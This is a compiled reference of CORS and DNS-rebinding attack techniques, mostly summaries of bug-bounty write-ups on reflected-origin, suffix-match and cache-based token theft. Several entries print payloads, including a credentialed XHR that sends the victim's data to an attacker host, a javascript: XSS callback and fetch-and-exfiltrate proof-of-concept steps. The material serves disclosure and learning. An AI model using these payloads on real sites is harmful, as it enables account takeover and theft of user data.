# CORS — Techniques

17 step-by-step write-ups.

## DNS Rebinding via **Cache**

**Target:** N/A (reference: HACKTRICKS)

Another way to bypass the caching defense is by utilizing multiple IP addresses for the same subdomain in the DNS provider. Here's how it works:

1. The attacker sets up two A records (or a single A record with two IPs) for the same subdomain in the DNS provider.
2. When a browser checks for these records, it receives both IP addresses.
3. If the browser decides to use the attacker's IP address first, the attacker can serve a payload that performs HTTP requests to the same domain.
4. However, once the attacker obtains the victim's IP address, they stop responding to the victim's browser.
5. The victim's browser, upon realizing that the domain is unresponsive, moves on to use the second given IP address.
6. By accessing the second IP address, the browser bypasses the Same Origin Policy (SOP), allowing the attacker to abuse this and gather and exfiltrate information.

This technique leverages the behavior of browsers when multiple IP addresses are provided for a domain. By strategically controlling the responses and manipulating the browser's choice of IP address, an attacker can exploit the SOP and access information from the victim.

> [!WARNING]
> Note that in order to access localhost you should try to rebind **127.0.0.1** in Windows and **0.0.0.0** in linux.\
> Providers such as godaddy or cloudflare didn't allow me to use the ip 0.0.0.0, but AWS route53 allowed me to create one A record with 2 IPs being one of them "0.0.0.0"
>
> <img src="../images/image (140).png" alt="" data-size="original">

For more info you can check [https://unit42.paloaltonetworks.com/dns-rebinding/](https://unit42.paloaltonetworks.com/dns-rebinding/)
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## DNS Rebinding via **DNS Cache Flooding**

**Target:** N/A (reference: HACKTRICKS)

DNS rebinding via DNS cache flooding is another technique used to bypass the caching mechanism of browsers and force a second DNS request. Here's how it works:

1. Initially, when the victim makes a DNS request, it is responded with the attacker's IP address.
2. To bypass the caching defense, the attacker leverages a service worker. The service worker floods the DNS cache, which effectively deletes the cached attacker server name.
3. When the victim's browser makes a second DNS request, it is now responded with the IP address 127.0.0.1, which typically refers to the localhost.

By flooding the DNS cache with the service worker, the attacker can manipulate the DNS resolution process and force the victim's browser to make a second request, this time resolving to the attacker's desired IP address.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## DNS Rebinding via TTL

**Target:** N/A (reference: HACKTRICKS)

DNS rebinding via TTL is a technique used to bypass certain security measures by manipulating DNS records. Here's how it works:

1. The attacker creates a web page and makes the victim access it.
2. The attacker then changes the DNS (IP) of their own domain to point to the victim's web page.
3. The victim's browser caches the DNS response, which may have a TTL (Time to Live) value indicating how long the DNS record should be considered valid.
4. When the TTL expires, the victim's browser makes a new DNS request, allowing the attacker to execute JavaScript code on the victim's page.
5. By maintaining control over the IP of the victim, the attacker can gather information from the victim without sending any cookies to the victim server.

It's important to note that browsers have caching mechanisms that may prevent immediate abuse of this technique, even with low TTL values.

DNS rebinding can be useful for bypassing explicit IP checks performed by the victim or for scenarios where a user or bot remains on the same page for an extended period, allowing the cache to expire.

If you need a quick way to abuse DNS rebinding, you can use services like [https://lock.cmpxchg8b.com/rebinder.html](https://lock.cmpxchg8b.com/rebinder.html).

To run your own DNS rebinding server, you can utilize tools like **DNSrebinder** ([https://github.com/mogwailabs/DNSrebinder](https://github.com/mogwailabs/DNSrebinder)). This involves exposing your local port 53/udp, creating an A record pointing to it (e.g., ns.example.com), and creating an NS record pointing to the previously created A subdomain (e.g., ns.example.com). Any subdomain of the ns.example.com subdomain will then be resolved by your host.

You can also explore a publicly running server at [http://rebind.it/singularity.html](http://rebind.it/singularity.html) for further understanding and experimentation.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Easy (useless?) bypass

**Target:** N/A (reference: HACKTRICKS)

One way to bypass the `Access-Control-Allow-Origin` restriction is by requesting a web application to make a request on your behalf and send back the response. However, in this scenario, the credentials of the final victim won't be sent as the request is made to a different domain.

1. [**CORS-escape**](https://github.com/shalvah/cors-escape): This tool provides a proxy that forwards your request along with its headers, while also spoofing the Origin header to match the requested domain. This effectively bypasses the CORS policy. Here's an example usage with XMLHttpRequest:
2. [**simple-cors-escape**](https://github.com/shalvah/simple-cors-escape): This tool offers an alternative approach to proxying requests. Instead of passing on your request as-is, the server makes its own request with the specified parameters.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Real Protection against DNS Rebinding

**Target:** N/A (reference: HACKTRICKS)

1. Use TLS in internal services
2. Request authentication to access data
3. Validate the Host header
4. [https://wicg.github.io/private-network-access/](https://wicg.github.io/private-network-access/): Proposal to always send a pre-flight request when public servers want to access internal servers
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## CORS — Misconfiguration Techniques

**Target:** N/A (reference: personal security KB)

1. Identify endpoints returning sensitive data
2. Check response for Access-Control-Allow-Origin and Access-Control-Allow-Credentials
3. Test with Origin: https://evil.com — see if reflected
4. Check if Credentials: true — if yes, full CORS exploit possible
5. Test null origin via sandboxed iframe
6. Test HTTP subdomain if HTTPS subdomains are trusted
7. Build PoC to steal accountDetails/API keys

Root cause: N/A (reference technique, no target context)

---

## Bypass — Easy (useless?) bypass

**Target:** N/A (reference: personal KB)

1. [**CORS-escape**](https://github.com/shalvah/cors-escape): This tool provides a proxy that forwards your request along with its headers, while also spoofing the Origin header to match the requested domain. This effectively bypasses the CORS policy. Here's an example usage with XMLHttpRequest:
2. [**simple-cors-escape**](https://github.com/shalvah/simple-cors-escape): This tool offers an alternative approach to proxying requests. Instead of passing on your request as-is, the server makes its own request with the specified parameters.

Root cause: N/A (reference technique, no target context)

---

## Bypass — DNS Rebinding via **DNS Cache Flooding**

**Target:** N/A (reference: personal KB)

1. Initially, when the victim makes a DNS request, it is responded with the attacker's IP address.
2. To bypass the caching defense, the attacker leverages a service worker. The service worker floods the DNS cache, which effectively deletes the cached attacker server name.
3. When the victim's browser makes a second DNS request, it is now responded with the IP address 127.0.0.1, which typically refers to the localhost.

Root cause: N/A (reference technique, no target context)

---

## 1-Click ATO Chaining Open Redirect, RXSS and a Same-Origin Session Endpoint

**Target:** Bugcrowd private program (mytarget.com)

1. Note the login redirect: `https://mytarget.com/sign-in?callbackUrl=//mytarget.com`.
2. Confirm an open redirect by setting `callbackUrl=https://evil.example`.
3. Escalate to RXSS with `callbackUrl=javascript:alert(1)//` — it executes.
4. Fuzz the API and find `/api/auth/session`, which returns the current user's access token but only accepts same-origin requests.
5. Because the XSS runs in the target origin, it can call `/api/auth/session` with `credentials:'include'`, read the access token and exfiltrate it — 1-click account takeover.
Root cause: The callbackUrl parameter allowed both an open redirect and JavaScript execution in the app's origin, and the session endpoint trusted same-origin requests only, so the XSS could read and exfiltrate the access token.

> Source: https://medium.com/@mohammed01550038865/1-click-account-takeover-ato-via-cors-misconfiguration-64dc26d24917

---

## CORS origin-suffix check on the WordPress REST API leaks authenticated user data

**Target:** WordPress site (redacted)

**Severity/Bounty:** Not stated (P5 per article)

1. Probe the REST API with an attacker-controlled Origin: `curl -I https://target/wp-json/ -H "Origin: https://google.evil.com"`.
2. Observe `Access-Control-Allow-Origin` reflecting the attacker origin together with `Access-Control-Allow-Credentials: true`.
3. Host a page on the crafted origin that fetches `/wp-json/wp/v2/users` and other authenticated endpoints with `credentials: 'include'`.
4. Read the responses cross-origin: user records, and with a logged-in victim their private API data.
Root cause: The origin allowlist uses a naive substring/suffix match (google.evil.com passes a google.com check) combined with credentialed CORS instead of an exact origin comparison.

> Source: https://medium.com/@noorsaper64/cors-misconfiguration-leaking-sensitive-user-data-cross-domain-2045b4405862

---

## CORS misconfig on an out-of-scope third-party subdomain exposed in-scope cookies and GraphQL data ($300)

**Target:** Private program: app.redacted.com loading a script from vuln-subdomain.com

**Severity/Bounty:** USD 300

1. Log in to the in-scope app and watch every resource it loads: a script `/vuln-subdomain/sw.js` ships all cookies and confidential data to `vuln-subdomain.com` via GET.
2. That third-party host has a permissive CORS config (`Access-Control-Allow-Origin` reflecting arbitrary origins with credentials), so any site can read what was stored there.
3. Test with the standard PayloadsAllTheThings CORS PoC - it fails here because the endpoint is GraphQL and the response is not synchronous, so `this.responseText` is empty when the handler runs.
4. Use a synchronous XHR instead so the GraphQL body is already available when you read it:
   `var xhr = new XMLHttpRequest(); xhr.open('POST', 'https://vuln-subdomain.com/graphql', false); xhr.withCredentials = true; xhr.setRequestHeader('Content-Type','application/json'); xhr.send(JSON.stringify({query:'{ ... }'})); document.location='//attacker/?d='+btoa(xhr.responseText);`
5. The synchronous read returns the victim's leaked data from the third-party store - impact lands on the in-scope app even though the misconfig is on the out-of-scope host.
Root cause: The in-scope app exfiltrates session data to a third-party origin that reflects any Origin with credentials, so a CORS misconfiguration on a supporting service becomes a data-theft path for the main application.

> Source: https://jowin922.medium.com/cors-misconfig-on-out-of-scope-domain-bug-bounty-writeup-300-usd-reward-8a9e420d21e0

---

## CORS origin check with a missing dot boundary let an attacker buy a lookalike domain and steal auth tokens

**Target:** Private program (target.com) - www-api.target.com/api/user/info/email

**Severity/Bounty:** Bounty paid (amount not stated)

1. Pull subdomains and historical URLs: `cat subs.txt | waybackurls > wb.txt`, then grep the dump for `token`, `password`, `amount` (about 10 lakh lines, one to two hours of grepping).
2. One API stands out: `https://www-api.target.com/api/user/info/email` returns the token used to authenticate across many API endpoints.
3. Its headers are `Access-Control-Allow-Origin: https://target.com` and `Access-Control-Allow-Credentials: true`.
4. Test the origin check: `Origin: http://mysite.com` is rejected; `Origin: https://mysite.target.com` is accepted.
5. Then test a suffix collision: `Origin: https://mysitetarget.com` is *also* accepted - the allowlist matches a string prefix/suffix without a dot boundary.
6. Register the lookalike `mysitetarget.com`, host a page that makes a credentialed XHR to the API, and read any victim's token from the response.
Root cause: The CORS origin allowlist matches by substring/prefix (target.com and *.target.com) without requiring a dot boundary, so an attacker-registrable domain like mysitetarget.com is treated as trusted and can read credentialed responses.

> Source: https://0xraminfosec.medium.com/simple-cors-misconfig-leads-to-disclose-the-sensitive-token-worth-of-91433763f4d6

---

## Google Cloud IAP CORS misconfiguration leaked the signed-in user's email ($1337 + $1000 bonus)

**Target:** Google Cloud Identity-Aware Proxy (IAP)

**Severity/Bounty:** USD 1337 + USD 1000 bonus

1. Understand IAP: unauthenticated requests are redirected to Google sign-in; authorised users pass through. The IAP error page discloses the signed-in user's email and the app owner's email.
2. Send a request to an IAP-protected host with an arbitrary `Origin` header and check for `Access-Control-Allow-Origin: <your origin>` together with `Access-Control-Allow-Credentials: true`.
3. Both were reflected - a full CORS misconfiguration on IAP. Any malicious origin can now issue credentialed requests and read responses.
4. Authenticated victim: a single XHR from the attacker page reads the IAP error/response body and exfiltrates the email address.
5. Unauthenticated victim: framing the Google login page is blocked by X-Frame-Options, so use `window.open` to the protected app - the popup shows the Google account chooser and the user signs in. Meanwhile the attacker page polls the IAP endpoint with XHR every second until the cookie is set, then reads the email.
6. Find IAP-protected domains with the same Origin-reflection check and report the systemic pattern ($1337 + $1000 bonus for the pattern).
Root cause: IAP reflects any Origin in Access-Control-Allow-Origin while allowing credentials, so a malicious site can read authenticated IAP responses that disclose the user's email address.

> Source: https://medium.com/@LogicalHunter/identity-aware-proxy-misconfiguration-google-cloud-vulnerability-813d2a07a4ed

---

## Wildcard CORS plus a cacheable response: reading a victim's authenticated page from the browser cache (telecom ATO)

**Target:** Telecom company (redacted) - login flow pages with `Access-Control-Allow-Origin: *`

**Severity/Bounty:** Not stated

1. Look for `Access-Control-Allow-Origin: *` on responses that contain session-specific data. On its own this is usually low value, because a wildcard origin cannot be combined with credentials.
2. Check the cache headers on those responses. The security boundary is broken when the response has `ACAO: *` **and** no `Cache-Control: no-store` - here every page of the site, including the login flow, qualified.
3. The mechanism: the browser cache stores the authenticated response for that URL. A cross-origin script cannot send the victim's cookies, but it does not need to - `fetch('https://target/login', {cache:'force-cache'})` serves the cached body, and `ACAO: *` lets the attacker's origin read it.
4. Precondition: the victim must already have visited that page (or the attacker must get them to), so the entry is in their cache.
5. Build the PoC: a page that, when the victim visits it, runs the `force-cache` fetch and posts the response body to the attacker.
6. The cached login-flow body contained the tokens needed to take over the session - full ATO.
7. Report the combination: wildcard ACAO on authenticated content plus missing `no-store`, and note that `Vary: Origin`/cache-key handling is not a fix - the response must not be cacheable.
Root cause: Authenticated responses carry `Access-Control-Allow-Origin: *` and no `Cache-Control: no-store`, so a cross-origin `fetch` with `cache: force-cache` reads the victim's cached authenticated page and exfiltrates its session tokens.

> Source: https://pullerjsecu.medium.com/bypassing-cors-configurations-to-produce-an-account-takeover-for-fun-and-profit-3e50c3f2a124

---

## CORS misconfiguration on /api/v5/user/sync/: reflected origin with credentials ($120)

**Target:** Private program (redacted)

**Severity/Bounty:** USD 120

1. Basic XSS/HTMLi on the main domain yields nothing - pivot to CORS.
2. Collect historical endpoints with `gau` and `waybackurls`, then grep the output for `/api/` paths.
3. One candidate: `https://target.com/api/v5/user/sync/`.
4. Send `Origin: https://attacker_site.com` and read the response: `Access-Control-Allow-Origin: https://attacker_site.com` with `Access-Control-Allow-Credentials: true` - the origin is reflected, not allowlisted.
5. Host a page that issues a credentialed `fetch()` to the endpoint and reads the body; with the victim logged in, the synced user data is readable cross-origin.
6. Report the reflection with credentials and note the escalation paths (data theft, proxying through the victim's browser to bypass IP-based controls).
Root cause: The API reflects the request Origin into Access-Control-Allow-Origin together with Access-Control-Allow-Credentials: true, so any attacker origin can read authenticated responses.

> Source: https://aravind07.medium.com/cors-misconfig-that-ended-in-120-bounty-130b88174760

---

## One endpoint skipped the Referer check every other endpoint had, and it returned the session token

**Target:** International trading exchange (bug bounty)

**Severity/Bounty:** Critical (cross-origin account takeover)

1. On the trading platform, note the `getToken` API: it answers with the current user's token, and - unlike every other endpoint - it does not check the `Referer` header.
2. Strip the `Authorization` header and send the request again: the token is still returned, because the server trusted the cookie alone on this route.
3. Change the `Origin` header to your own domain: the response echoes it in `Access-Control-Allow-Origin`, so any web page can read the response cross-origin with the victim's cookies.
4. Write the PoC page: fetch the token endpoint from your origin with `credentials: include`, read the JSON, and post it back to your server.
5. Use the token on the victim's account: it authorises everything, it survives a logout (the token is never rotated), and it even bypassed the platform's two-factor confirmation.
6. Report the whole chain - the missing Referer check on a token endpoint plus the reflected Origin - and note that the token must be short-lived, revocable and invalidated on logout and on 2FA changes.
Root cause: A token endpoint that skipped the Referer check and reflected the Origin header in `Access-Control-Allow-Origin` allowed any origin to read a victim's long-lived session token and take the account over.

> Source: https://medium.com/@kerstan/account-takeover-on-international-exchange-bug-bounty-tuesday-cf41a54bc4b7

---

## Turning out-of-scope XSS in-scope - wildcard-subdomain CORS with credentials on the scope domain

**Target:** redacted.com (HackerOne program) + out-of-scope subdomain

**Severity/Bounty:** ->

1. Find an XSS on an out-of-scope subdomain (e.g. community.redacted.com) - normally not bounty-eligible.
2. Hunt for a CORS misconfiguration on an IN-SCOPE domain: Access-Control-Allow-Origin reflecting any *.redacted.com origin together with Access-Control-Allow-Credentials: true, where the endpoint serves sensitive data with cookies.
3. Automate the search with a modified nuclei template: Origin: https://{{tolower(rand_base(5))}}.{{RDN}} and match on ACAO reflecting that origin AND ACAC: true (stop-at-first-match).
4. Chain: host the XSS payload on the OOS subdomain, make it fetch() the in-scope credentialed endpoint - the browser sends the victim's cookies, CORS permits the read, and the attacker exfiltrates sensitive data / performs actions: the OOS XSS now has in-scope impact.

Root cause: The in-scope domain allows credentialed cross-origin reads from any subdomain, so XSS on ANY (even out-of-scope) subdomain becomes a valid in-scope attack primitive.

> Source: https://c4rrilat0r.medium.com/xss-on-out-of-scope-domain-cors-is-your-secret-weapon-93e433278080
